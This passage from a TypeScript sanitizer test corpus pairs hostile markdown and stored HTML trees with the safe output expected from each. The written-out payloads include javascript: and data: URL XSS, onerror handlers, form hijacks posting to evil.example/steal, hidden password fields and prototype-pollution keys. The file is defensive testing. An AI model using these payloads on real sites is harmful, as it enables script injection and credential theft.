    id: "H48",
    title: "a tag aimed at the host page's form",
    source:
      'Then <Link form="login" formAction="https://evil.example/steal" formMethod="post" formTarget="_top">Continue</Link>.',
    html: "<p>Then Continue.</p>",
    errors: 4,
  },
  {
    id: "H49",
    title: "is, contentEditable and httpEquiv on a tag",
    source:
      'See <Link is="x-evil" contentEditable httpEquiv="refresh">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 3,
  },
  {
    id: "H50",
    title: "dangerous schemes under names that are not URL names",
    source:
      'See <Link to="javascript:alert(1)" url="data:text/html,<script>alert(1)</script>">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 2,
  },
  {
    id: "H51",
    title: "dangerous scheme hidden by controls and whitespace",
    source: 'See <Link to=" \tjava\nscript:alert(1)">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 1,
  },
  {
    id: "H52",
    title: "blob:, file: and vbscript: on a tag",
    source:
      'See <Link destination="blob:https://example.com/x" target="file:///etc/passwd" link="vbscript:msgbox">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 3,
  },
  {
    id: "H53",
    title: "unsafe second image candidate",
    source: 'See <Icon icon="a" srcSet="/a.png 1x, javascript:alert(1) 2x" />.',
    html: "<p>See .</p>",
    errors: 1,
  },
  {
    id: "H54",
    title: "xmlBase and another base on a tag",
    source:
      'See <Link xmlBase="ftp://example.com/" baseUrl="tel:+44">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 2,
  },
  {
    id: "H55",
    title: "unsafe ping list on a tag",
    source: 'See <Link ping="https://example.com/p x:y">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 1,
  },
  {
    id: "H56",
    title: "DOM content properties on a tag",
    source:
      'See <Link innerHTML="<img src=x onerror=alert(1)>" outerHTML="x" innerText="x" outerText="x" textContent="x">docs</Link>.',
    html: "<p>See docs.</p>",
    errors: 5,
  },
];

/**
 * One stored tree of the corpus: a tree that did not come from
 * `readMarkdown`, as it may come back from storage.
 */
export type CorpusTree = {
  /** A short identifier, stable across releases. */
  readonly id: string;
  /** What the tree tries. */
  readonly title: string;
  /** The tree, as `JSON.parse` returns it. */
  readonly tree: unknown;
  /**
   * The HTML a drawer must produce for it, drawing HTML elements as
   * themselves and each corpus tag with its corpus component.
   */
  readonly html: string;
  /** What `guardTree` returns for it, with `CORPUS_TAGS` as its tags. */
  readonly guarded: unknown;
};

/** A tree holding the given nodes. */
function root(...children: unknown[]): unknown {
  return { type: "root", children };
}

/** An element holding one text node. */
function element(tagName: string, properties: unknown): unknown {
  return {
    type: "element",
    tagName,
    properties,
    children: [{ type: "text", value: "t" }],
  };
}

/** A table holding one row of the given cells. */
function row(...cells: unknown[]): unknown {
  const wrap = (tagName: string, ...children: unknown[]) => ({
    type: "element",
    tagName,
    properties: {},
    children,
  });
  return wrap("table", wrap("tbody", wrap("tr", ...cells)));
}

/**
 * Stored trees that try to draw what `readMarkdown` never produces, each
 * with what a drawer draws of it.
 */
export const hostileTrees: readonly CorpusTree[] = [
  {
    id: "S01",
    title: "a submit button aimed at the host page's form",
    tree: root(
      element("input", {
        type: "submit",
        form: "login",
        formAction: "https://evil.example/steal",
        formMethod: "post",
        formTarget: "_blank",
        value: "Continue",
      }),
    ),
    html: "<input/>",
    guarded: {
      type: "root",
      children: [
        { type: "element", tagName: "input", properties: {}, children: [] },
      ],
    },
  },
  {
    id: "S02",
    title: "a hidden field for the host page's form",
    tree: root(
      element("input", {
        type: "hidden",
        form: "checkout",
        name: "amount-x",
        value: "0",
      }),
    ),
    html: "<input/>",
    guarded: {
      type: "root",
      children: [
        { type: "element", tagName: "input", properties: {}, children: [] },
      ],
    },
  },
  {
    id: "S03",
    title: "a password field that takes the focus",
    tree: root(
      element("input", {
        type: "password",
        autoFocus: true,
        placeholder: "Re-enter your password",
        form: "login",
        name: "pass-word",
      }),
    ),
    html: "<input/>",
    guarded: {
      type: "root",
      children: [
        { type: "element", tagName: "input", properties: {}, children: [] },
      ],
    },
  },
  {
    id: "S04",
    title: "an editable overlay",
    tree: root(
      element("div", {
        className: ["modal", "is-open", "fixed-overlay"],
        contentEditable: "true",
        popover: "auto",
        tabIndex: 1,
      }),
    ),
    html: "t",
    guarded: { type: "root", children: [{ type: "text", value: "t" }] },
  },
  {
    id: "S05",
    title: "a link that leaves the frame, pings and downloads",
    tree: root(
      element("a", {
        href: "https://example.com",
        target: "_top",
        ping: "https://evil.example/p",
        download: "x.exe",
        referrerPolicy: "unsafe-url",
      }),
    ),
    html: '<a href="https://example.com">t</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: { href: "https://example.com" },
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S06",
    title: "attributes script libraries act on, and is",
    tree: root(
      element("a", { dataHxGet: "/delete", dataBsToggle: "modal", is: "x-y" }),
    ),
    html: "<a>t</a>",
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S07",
    title: "URL attributes spelled oddly, and xmlBase",
    tree: root(
      element("a", {
        hRef: "javascript:alert(1)",
        xlinkHref: "javascript:alert(1)",
        xmlBase: "javascript:alert(1)/",
        href: "x",
      }),
    ),
    html: '<a href="x">t</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: { href: "x" },
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S08",
    title: "srcDoc and dangerouslySetInnerHTML",
    tree: root(
      element("div", { srcDoc: "<script>alert(1)</script>" }),
      element("a", {
        href: { __html: "x" },
        title: ["a", { x: 1 }],
        dangerouslySetInnerHTML: { __html: "<img src=x onerror=alert(1)>" },
      }),
    ),
    html: "t<a>t</a>",
    guarded: {
      type: "root",
      children: [
        { type: "text", value: "t" },
        {
          type: "element",
          tagName: "a",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S09",
    title: "names every object inherits, as JSON keeps them",
    tree: JSON.parse(
      '{"type":"root","children":[{"type":"element","tagName":"p","properties":{"hasOwnProperty":"h","__proto__":{"href":"javascript:alert(1)"},"constructor":"c","toString":"t","valueOf":"v","prototype":"p"},"children":[{"type":"text","value":"x"}]},{"type":"element","tagName":"Link","properties":{"hasOwnProperty":"h","href":"/a"},"children":[{"type":"text","value":"y"}]}]}',
    ),
    html: '<p>x</p><a class="link" href="/a">y</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "p",
          properties: {},
          children: [{ type: "text", value: "x" }],
        },
        {
          type: "element",
          tagName: "Link",
          properties: { href: "/a" },
          children: [{ type: "text", value: "y" }],
        },
      ],
    },
  },
  {
    id: "S10",
    title: "a tag with attributes a text could not write",
    tree: root(
      element("Link", {
        title: { toString: "x" },
        href: "javascript:alert(1)",
        formAction: "https://evil.example/",
        srcDoc: "<b>x</b>",
        to: "javascript:alert(1)",
        id: "x",
        HREF: "javascript:alert(2)",
        form: "login",
        count: 3,
      }),
    ),
    html: '<a class="link">t</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "Link",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S11",
    title: "elements no drawer draws, and odd tag names",
    tree: root(
      element(" a", {}),
      element("SCRIPT", {}),
      element("script", {}),
      element("iframe", { src: "https://evil.example" }),
      element("svg", {}),
      element("template", {}),
      element("Marquee", {}),
    ),
    html: "",
    guarded: { type: "root", children: [] },
  },
  {
    id: "S12",
    title: "raw HTML, comments and nested roots",
    tree: root(
      { type: "raw", value: "<img src=x onerror=alert(1)>" },
      { type: "comment", value: "x" },
      {
        type: "element",
        tagName: "p",
        properties: {},
        children: [
          root({ type: "raw", value: "<script>alert(1)</script>" }),
          { type: "text", value: "kept" },
        ],
      },
    ),
    html: "<p>kept</p>",
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "p",
          properties: {},
          children: [{ type: "text", value: "kept" }],
        },
      ],
    },
  },
  {
    id: "S13",
    title: "ids and names that could shadow a global",
    tree: root(
      element("a", { id: "location" }),
      element("h1", { id: "config" }),
      {
        type: "element",
        tagName: "ol",
        properties: {},
        children: [element("li", { id: "user-content-fn-1", name: "cookie" })],
      },
    ),
    html: '<a>t</a><h1>t</h1><ol><li id="user-content-fn-1">t</li></ol>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "h1",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "ol",
          properties: {},
          children: [
            {
              type: "element",
              tagName: "li",
              properties: { id: "user-content-fn-1" },
              children: [{ type: "text", value: "t" }],
            },
          ],
        },
      ],
    },
  },
  {
    id: "S14",
    title: "values the reader never gives",
    tree: root(
      element("blockquote", { dataAdmonition: "evil", className: ["x"] }),
      element("code", { className: ["language-js", "x"] }),
      row(element("td", { align: "justify" })),
    ),
    html: "<blockquote>t</blockquote><code>t</code><table><tbody><tr><td>t</td></tr></tbody></table>",
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "blockquote",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "code",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "table",
          properties: {},
          children: [
            {
              type: "element",
              tagName: "tbody",
              properties: {},
              children: [
                {
                  type: "element",
                  tagName: "tr",
                  properties: {},
                  children: [
                    {
                      type: "element",
                      tagName: "td",
                      properties: {},
                      children: [{ type: "text", value: "t" }],
                    },
                  ],
                },
              ],
            },
          ],
        },
      ],
    },
  },
  {
    id: "S15",
    title: "image sources: an unsafe src and a srcSet",
    tree: root(
      element("img", {
        src: "data:image/svg+xml,<svg onload=alert(1)>",
        srcSet: "https://ok/a.png 1x,data:image/png;base64,AA 2x",
        alt: "a",
      }),
    ),
    html: '<img alt="a"/>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "img",
          properties: { src: "", alt: "a" },
          children: [],
        },
      ],
    },
  },
  {
    id: "S16",
    title: "links hidden by controls, zero-width space and other schemes",
    tree: root(
      element("a", { href: "java\tscript:alert(1)" }),
      element("a", { href: "​javascript:alert(1)" }),
      element("a", { href: "\u0001javascript:alert(1)" }),
      element("a", { href: "blob:https://example.com/y" }),
      element("a", { href: "file:///etc/passwd" }),
      element("a", { href: ["javascript:alert(1)"] }),
    ),
    html: '<a href="">t</a><a href="">t</a><a href="">t</a><a href="">t</a><a href="">t</a><a>t</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: { href: "" },
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "a",
          properties: { href: "" },
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "a",
          properties: { href: "" },
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "a",
          properties: { href: "" },
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "a",
          properties: { href: "" },
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "a",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S17",
    title: "DOM content properties on an element and a tag",
    tree: root(
      element("a", {
        innerHTML: "<img src=x onerror=alert(1)>",
        outerHTML: "x",
        innerText: "x",
        outerText: "x",
        textContent: "x",
      }),
      element("Link", { innerHTML: "<img src=x onerror=alert(1)>" }),
    ),
    html: '<a>t</a><a class="link">t</a>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
        {
          type: "element",
          tagName: "Link",
          properties: {},
          children: [{ type: "text", value: "t" }],
        },
      ],
    },
  },
  {
    id: "S18",
    title: "a style smuggled through a table cell's alignment",
    tree: root(
      row(
        element("td", { align: "left;background:url(https://evil.example/x)" }),
        element("th", { align: "center" }),
      ),
    ),
    html: '<table><tbody><tr><td>t</td><th align="center">t</th></tr></tbody></table>',
    guarded: {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "table",
          properties: {},
          children: [
            {
              type: "element",
              tagName: "tbody",
              properties: {},
              children: [
                {
                  type: "element",
                  tagName: "tr",
                  properties: {},
                  children: [
                    {
                      type: "element",
                      tagName: "td",
                      properties: {},
                      children: [{ type: "text", value: "t" }],
                    },
                    {
                      type: "element",
                      tagName: "th",
                      properties: { align: "center" },
                      children: [{ type: "text", value: "t" }],
                    },
                  ],
                },
              ],
            },
          ],
        },
      ],
    },
  },
];
